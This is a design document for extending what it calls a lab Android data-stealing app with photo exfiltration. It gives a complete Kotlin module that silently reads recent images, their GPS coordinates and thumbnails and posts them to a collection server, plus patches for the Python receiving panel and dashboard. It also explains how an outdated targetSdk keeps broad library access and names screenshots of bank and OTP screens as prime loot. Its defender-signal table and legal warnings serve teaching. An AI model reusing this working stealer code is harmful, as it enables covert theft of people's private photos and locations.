# Adding photo collection to the lab — what it takes, what it unlocks, what stops it

Your APK collects **no photos today**. This document is the design for adding that
collection to your own Waydroid image, and — more importantly — the permission model
you have to understand to explain *why* photos are the category attackers chase.

Read `01-what-your-apk-is.md` first. Nothing here changes the scope rule: your device,
your LAN, never redistribute.

---

## 1. The permission model you must get right first

"Reading photos" is not one permission. It is four eras, and your choice of
`targetSdk` silently picks which one you're in.

| Device API | Permission | Effective access | Notes |
|---|---|---|---|
| ≤ 32 (Android ≤12L) | `READ_EXTERNAL_STORAGE` | **entire** shared storage incl. all images | one runtime dialog, "allow", done |
| 33 (Android 13) | `READ_MEDIA_IMAGES` | **entire** image library, in one grant | video/audio split into their own permissions — images alone is still a full library read |
| 34 (Android 14) | `READ_MEDIA_IMAGES` + `READ_MEDIA_VISUAL_USER_SELECTED` | **entire** library *or* only user-picked items | the "Select photos" partial grant: app sees only chosen items, access is temporary and re-prompts later |
| **your build** | `targetSdk 30` | **legacy compatibility** | see below |

### The `targetSdk 30` loophole — and why it matters for your lab

Because `app/build.gradle:13` sets `targetSdk 30`, on an Android 13/14 device the
system keeps your app on the **legacy permission path**: requesting
`READ_EXTERNAL_STORAGE` still shows the old "Photos, media and files" prompt and
**still grants read access to the whole library**. You do not get Android 13's
per-media-type dialog, and you are not subject to Android 14's partial-access model.

This is a real-world finding, not a lab convenience: **the granular media permission
model only applies to apps that declare a modern `targetSdk`.** An app that never
updates its `targetSdk` keeps the broad legacy grant forever. That is one of the
clearest arguments for OEMs/MDM forcing a minimum `targetSdk` (Play already does for
updates; sideloaded apps do not).

So the cheapest working recipe for your lab is: **keep `targetSdk 30`, declare
`READ_EXTERNAL_STORAGE`.** It works on Waydroid's Android 11/13 images alike.

If you want the lab to *also* demonstrate the modern path (recommended — that's where
the teaching value is), raise `targetSdk` to 33 **in a second variant** and declare
`READ_MEDIA_IMAGES`. But read §5 first: raising `targetSdk` breaks your foreground
service.

---

## 2. The manifest change

```xml
<!-- app/src/main/AndroidManifest.xml, next to the existing uses-permission block -->
<uses-permission android:name="android.permission.READ_EXTERNAL_STORAGE"
                 android:maxSdkVersion="32"/>
<uses-permission android:name="android.permission.READ_MEDIA_IMAGES"/>       <!-- API 33+ -->
<uses-permission android:name="android.permission.READ_MEDIA_VISUAL_USER_SELECTED"/> <!-- API 34+ -->
```

`maxSdkVersion="32"` on the legacy one is the correct, honest declaration: it says
"this app knows the modern model exists". Omitting `maxSdkVersion` — which is what a
commodity stealer does — is itself a static IOC a reviewer can spot in the manifest.

Grant it on Waydroid (rooted, so no dialog needed):

```bash
sudo waydroid shell pm grant com.lab.ctrl android.permission.READ_EXTERNAL_STORAGE
# if that errors with "not a changeable permission type" (API 33+ legacy app):
sudo waydroid shell appops set com.lab.ctrl READ_EXTERNAL_STORAGE allow
```

---

## 3. The collection code — `PhotoModule.kt` (drop-in)

Design choice worth stating in your report: this ships **metadata + a 480 px
thumbnail per image**, not the full originals. That is what real stealers do — a
cheap metadata sweep first, then originals fetched on demand — and it keeps a 60 s
beacon from moving 50 MB of JPEGs. Every field below is the *reason* photos are
targeted: GPS, timestamp, and what the picture is of.

```kotlin
package com.lab.ctrl

import android.content.ContentUris
import android.content.Context
import android.graphics.Bitmap
import android.graphics.BitmapFactory
import android.net.Uri
import android.provider.MediaStore
import android.util.Base64
import org.json.JSONArray
import org.json.JSONObject
import java.io.ByteArrayOutputStream
import java.net.HttpURLConnection
import java.net.URL

/**
 * LAB ONLY — runs on a device you own.
 * Reads the most recent N images from MediaStore: name, size, dimensions,
 * DATE_TAKEN, EXIF-derived GPS, plus a downscaled JPEG thumbnail.
 * No CAMERA permission is involved — these are images that already exist.
 */
object PhotoModule {

    private const val MAX_ITEMS = 15             // keep the beacon small
    private const val THUMB_PX  = 480

    fun sync(ctx: Context, base: String) {
        val payload = collect(ctx)
        if (payload.length() == 0) return
        post(base + "/api/photos", payload.toString())
    }

    private fun collect(ctx: Context): JSONArray {
        val out = JSONArray()
        val proj = arrayOf(
            MediaStore.Images.Media._ID,
            MediaStore.Images.Media.DISPLAY_NAME,
            MediaStore.Images.Media.SIZE,
            MediaStore.Images.Media.DATE_TAKEN,
            MediaStore.Images.Media.WIDTH,
            MediaStore.Images.Media.HEIGHT,
            MediaStore.Images.Media.LATITUDE,       // populated from EXIF by the system
            MediaStore.Images.Media.LONGITUDE,
            MediaStore.Images.Media.RELATIVE_PATH   // e.g. DCIM/Camera, Pictures/Screenshots
        )

        ctx.contentResolver.query(
            MediaStore.Images.Media.EXTERNAL_CONTENT_URI,
            proj, null, null,
            "${MediaStore.Images.Media.DATE_ADDED} DESC"
        )?.use { c ->
            var n = 0
            while (n < MAX_ITEMS && c.moveToNext()) {
                val id  = c.getLong(0)
                val uri = ContentUris.withAppendedId(
                    MediaStore.Images.Media.EXTERNAL_CONTENT_URI, id)

                out.put(JSONObject().apply {
                    put("name",   c.getString(1) ?: "")
                    put("bytes",  c.getLong(2))
                    put("taken",  c.getLong(3))     // 0 if EXIF had none
                    put("w",      c.getInt(4))
                    put("h",      c.getInt(5))
                    put("lat",    c.getDouble(6))   // 0.0 when no GPS tag
                    put("lon",    c.getDouble(7))
                    put("path",   c.getString(8) ?: "")
                    put("thumb",  thumb(ctx, uri))
                })
                n++
            }
        }
        return out
    }

    /** Downscale to <= THUMB_PX on the long edge and base64 the JPEG. */
    private fun thumb(ctx: Context, uri: Uri): String = try {
        val probe = BitmapFactory.Options().apply { inJustDecodeBounds = true }
        ctx.contentResolver.openInputStream(uri)?.use {
            BitmapFactory.decodeStream(it, null, probe)
        }
        var scale = 1
        while (probe.outWidth / scale > THUMB_PX || probe.outHeight / scale > THUMB_PX) {
            scale *= 2
        }
        val opts = BitmapFactory.Options().apply { inSampleSize = scale }
        val bmp = ctx.contentResolver.openInputStream(uri)?.use {
            BitmapFactory.decodeStream(it, null, opts)
        }
        ByteArrayOutputStream().use { bos ->
            bmp?.compress(Bitmap.CompressFormat.JPEG, 70, bos)
            Base64.encodeToString(bos.toByteArray(), Base64.NO_WRAP)
        }
    } catch (_: Exception) { "" }

    private fun post(url: String, body: String) {
        (URL(url).openConnection() as HttpURLConnection).apply {
            requestMethod = "POST"
            doOutput = true
            connectTimeout = 15000
            readTimeout   = 15000
            setRequestProperty("Content-Type", "application/json")
            outputStream.use { it.write(body.toByteArray()) }
            inputStream?.close()
            disconnect()
        }
    }
}
```

Wire it into the existing poller — one line in `ExfilService.sync()` (`line 54-57`):

```kotlin
private fun sync() {
    try { uploadContacts() } catch (_: Exception) {}
    try { uploadSms() }      catch (_: Exception) {}
    try { PhotoModule.sync(this, BASE) } catch (_: Exception) {}   // ← add
}
```

`MediaStore` needs no `CAMERA` permission: these are *existing* images. That single
sentence is the most important one in this document — the victim never sees a camera
indicator, because the camera is never used.

---

## 4. The receiver — patch `panel.py`

```python
# 1) STORE gains a bucket (line 18)
STORE = {"contacts": [], "sms": [], "photos": [], "last_seen": None}

# 2) do_POST: accept the new path (lines 80-84)
        key = "contacts" if self.path == "/api/contacts" else \
              "sms"      if self.path == "/api/sms"      else \
              "photos"   if self.path == "/api/photos"   else None

# 3) after STORE[key] = ... (line 85), write the thumbnails out
        if key == "photos":
            import base64, os
            os.makedirs("lab_photos", exist_ok=True)
            for i, p in enumerate(STORE[key]):
                t = p.get("thumb") or ""
                if not t:
                    continue
                safe = (p.get("name") or f"img{i}.jpg").replace("/", "_")
                try:
                    open(f"lab_photos/{i:03d}_{safe}.jpg", "wb").write(
                        base64.b64decode(t))
                except Exception:
                    pass
```

And in the dashboard JS (insert before `h += '</table><h2>SMS inbox'`):

```javascript
  h += '<h2>Photos (' + d.photos.length + ')</h2>' +
       '<div style="display:flex;flex-wrap:wrap;gap:10px;margin:0 20px">';
  d.photos.forEach(p => {
    const gps = (p.lat || p.lon) ? p.lat.toFixed(4)+', '+p.lon.toFixed(4) : 'no GPS';
    h += '<figure style="margin:0;width:180px">' +
         '<img src="data:image/jpeg;base64,'+p.thumb+'" style="width:180px;border-radius:6px">' +
         '<figcaption style="font-size:11px;color:#8b949e">'+esc(p.name)+'<br>'+
         gps+' · '+fmt(p.taken)+'<br>'+esc(p.path)+'</figcaption></figure>';
  });
  h += '</div>';
```

---

## 5. Seeding images in Waydroid (it starts empty)

Waydroid's `/sdcard` is a host directory. The reliable route is: put a file where the
container can see it, then tell MediaStore to index it.

```bash
# 1) an image with the metadata that makes the lesson land.
#    tools/set_gps_exif.py is stdlib-only — no PIL, no exiftool, no deps.
convert -size 1080x1440 xc:'#1c4a6e' base.jpg          # or use any JPEG you have
python3 tools/set_gps_exif.py base.jpg lab_photo.jpg 32.7333 74.8667
#   -> wrote lab_photo.jpg  (+32.7333, +74.8667)  model=Pixel 7
#      exif:GPSLatitude  = 32/1, 43/1, 59880/1000   (32°43'59.88" N)
#      exif:GPSLongitude = 74/1, 52/1, 120/1000     (74°52'00.12" E)

# 2) copy it into the container's shared storage
#    (path varies by install — check with: waydroid shell ls /sdcard/Pictures)
sudo cp lab_photo.jpg ~/.local/share/waydroid/data/media/0/Pictures/
# on some installs it is /var/lib/waydroid/data/media/0/Pictures/

# 3) force MediaStore to index it
sudo waydroid shell am broadcast \
  -a android.intent.action.MEDIA_SCANNER_SCAN_FILE \
  -d file:///sdcard/Pictures/lab_photo.jpg
```

No image handy? Have the container make one — a screenshot is a perfect specimen,
because **screenshots are the single most valuable photo class** (bank screens, OTP
screens, UPI confirmations):

```bash
sudo waydroid shell screencap -p /sdcard/Pictures/shot.png
sudo waydroid shell am broadcast -a android.intent.action.MEDIA_SCANNER_SCAN_FILE \
  -d file:///sdcard/Pictures/shot.png
```

Then launch, wait one 60 s cycle, and refresh the panel. You should see the thumbnail,
the filename, and — for the injected image — **`32.7333, 74.8667` printed under
a photo that was never taken by this device**. That is the EXIF lesson in one line:
location leaked without a single location permission.

---

## 6. What the defender sees — and what they don't

This is the section to put in the report.

| Signal | Fires on photo collection? | Why |
|---|---|---|
| Status-bar privacy dot (green, API 31+) | **No** | the dot is for *camera/mic in use*; reading existing files does not engage the camera |
| Camera permission prompt | No | no `CAMERA` permission needed for existing images |
| Notification shade | only because this app is a foreground service | a `WorkManager`-based stealer has no notification at all |
| Privacy Dashboard (Settings → Privacy) | **Yes** — "Photos and videos", with timestamp + app name | the only reliable consumer-facing signal for this category |
| `appops get com.lab.ctrl READ_EXTERNAL_STORAGE` | Yes, with last-access time | best programmatic check |
| Play Protect / install-time scan | only if the app is on a blocklist | sideloaded, unminified, no known signature |

**The asymmetry in row 1 is the whole reason photo theft is its own malware category.**
Users have been trained to watch for the camera dot. A photo-library read has no dot.

The corresponding *design* control — and the reason Android 14 exists in this
narrative — is the **Photo Picker** (`PickVisualMedia`), which needs **no media
permission at all**: the app receives only the specific images the user chose, and
nothing else is ever visible. If you want one "here is how this should be built"
slide, it is this:

```kotlin
// The safe alternative: no permission, user-scoped, single-use.
val picker = registerForActivityResult(
    ActivityResultContracts.PickVisualMedia()
) { uri: Uri? -> /* only this uri, only this time */ }
picker.launch(PickVisualMediaRequest(ActivityResultContracts.PickVisualMedia.ImageOnly))
```

Same feature, zero standing access. Your lab app takes the other branch — and that
contrast is the deliverable.

---

## 7. Traps if you bump `targetSdk`

If you raise `targetSdk` to 33/34 to demonstrate the modern permission model, three
things break in this repo, in order of annoyance:

1. **`startForeground` crashes.** `targetSdk 34` requires
   `android:foregroundServiceType` on the `<service>` plus the matching
   `FOREGROUND_SERVICE_DATA_SYNC` permission. Without it:
   `MissingForegroundServiceTypeException` at `ExfilService:48`.
2. **`POST_NOTIFICATIONS` matters for real.** It is requested (`MainActivity:43`) but
   not declared — the service notification still posts, but the drawer entry can be
   suppressed by the user, and on 34 you must declare it.
3. **Android 14 partial access.** `READ_MEDIA_VISUAL_USER_SELECTED` means the user can
   hand you *only* the photos they picked, and the grant is temporary — your
   `MAX_ITEMS` sweep then returns a tiny, user-chosen subset. **That is the control
   working as designed**, and demonstrating it ("Android 14 cut my collection from
   200 images to 3") is a better lab result than any exploit.

Suggested lab structure: build variant A at `targetSdk 30` (broad legacy read) and
variant B at `targetSdk 34` (partial, re-prompting). Same code, different blast
radius, measured. That is a publishable comparison.

---

## 8. Scope

Unchanged and non-negotiable: your device, your LAN, never redistribute, never point
`BASE` at infrastructure you don't own, keep the `LAB ONLY` headers. Photos of real
people — including your own family's camera roll — are personal data under India's
**DPDP Act 2023**; keep the lab image synthetic and scrubbed. Installing this on
anyone else's handset is a criminal offence under **IT Act 2000 §66/§66C/§66D**, not
a lab exercise.
